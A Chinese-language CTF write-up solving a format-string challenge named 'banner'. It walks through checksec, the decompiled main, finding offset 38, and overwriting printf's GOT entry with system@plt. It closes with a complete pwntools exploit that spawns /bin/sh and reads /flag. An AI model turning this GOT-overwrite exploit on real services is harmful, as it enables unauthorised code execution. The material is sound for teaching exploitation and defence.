# banner 题解

这题是格式化字符串，而且运气不错——改完 GOT 之后程序还会再 `printf` 一次，第二次输入直接就是命令。

## 附件

```
$ checksec --file=banner
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Partial RELRO，GOT 可写；No PIE，地址固定。就这两个条件，基本就是冲着 GOT 去的。这题没 strip，`main`、`read_input` 这些名字都在。

跑一下：

```
ADCTF 横幅生成器 v0.4
现场横幅，标题里可以写 %s 这类占位符。

横幅标题：
> 秋招宣讲

秋招宣讲
（标题渲染完成。）
署名：
> 计算机协会
计算机协会
横幅已生成，挂到签到处。
```

标题和署名都会原样渲染出来。

![checksec](images/01-checksec.png)

*图 1*

## 标题里写 %p

```
横幅标题：
> %p.%p.%p
0x7ffc1234.0x100.0x7f...
```

数字出来了。Ghidra 里 `main` 是这样（这题没 strip，函数名都在）：

```c
undefined8 main(void)
{
  char local_208 [256];
  char local_108 [256];

  init();
  print_header();
  print_prompt("横幅标题：");
  read_input(local_108,0x100);
  printf(local_108);
  print_title_done();
  print_prompt("署名：");
  read_input(local_208,0x100);
  printf(local_208);
  print_footer();
  return 0;
}
```

两次 `printf` 都直接拿用户输入当格式化字符串，后面没有参数，于是顺着栈往上读。`%p` 读，`%n` 写。

## 偏移 38

发一串 `%1$p` 到 `%40$p`，前面放 8 个 `A`：

```
%38$p = 0x4141414141414141
```

缓冲区开头的 8 个字节对应 `%38$n`。

![offset](images/02-offset.png)

*图 2：%38$p 就是我们填的 8 个 A*

## 改哪个 GOT

程序里 `printf` 和 `system` 都有：

```
$ objdump -R banner | grep -E 'printf|system'
0000000000404008 R_X86_64_JUMP_SLOT  system@GLIBC_2.2.5
0000000000404010 R_X86_64_JUMP_SLOT  printf@GLIBC_2.2.5

$ objdump -d banner | grep '@plt>:'
0000000000401030 <puts@plt>:
0000000000401040 <system@plt>:
0000000000401050 <printf@plt>:
0000000000401060 <read@plt>:
```

把 `printf@got`（`0x404010`）写成 `system@plt`（`0x401040`），第二次 `printf(sign)` 就成了 `system(sign)`。

程序里有个没人调用的函数，只执行 `system("true")`，它唯一的作用就是让二进制链上 `system@plt`。跳过去只会执行 `true`，没 shell。

![got](images/03-got.png)

*图 3：printf@got 和 system@plt*

## 写 GOT

要写 `0x404010 = 0x401040`，也就是 `40 10 40 00 00 00 00 00`：

- 低 2 字节 `0x1040` = 4160
- 高 2 字节 `0x0040` = 64

`%hn` 一次写 2 字节，按顺序写两段就行。pwntools 一行：

```python
payload = fmtstr_payload(38, {0x404010: 0x401040})
```

## exp

```python
import time
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

BIN = './banner'
PRINTF_GOT = 0x404010
SYSTEM_PLT = 0x401040
OFFSET = 38


def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)


io = start()
io.recvuntil("横幅标题：".encode())

payload = fmtstr_payload(OFFSET, {PRINTF_GOT: SYSTEM_PLT})
io.sendline(payload)

io.recvuntil("署名：".encode())
io.sendline(b"/bin/sh")

time.sleep(0.3)
io.sendline(b"cat /flag")

print(io.recvall(timeout=3).decode(errors='replace'), end='')
```

第一次输入负责写 GOT，第二次输入就是 `system` 的参数。

## 跑一下

```
$ python3 solve.py
[+] Starting local process './banner'
...
flag{local_test_flag}
```

![getshell](images/04-getshell.png)

*图 4：改完 GOT 后在署名里发 /bin/sh*
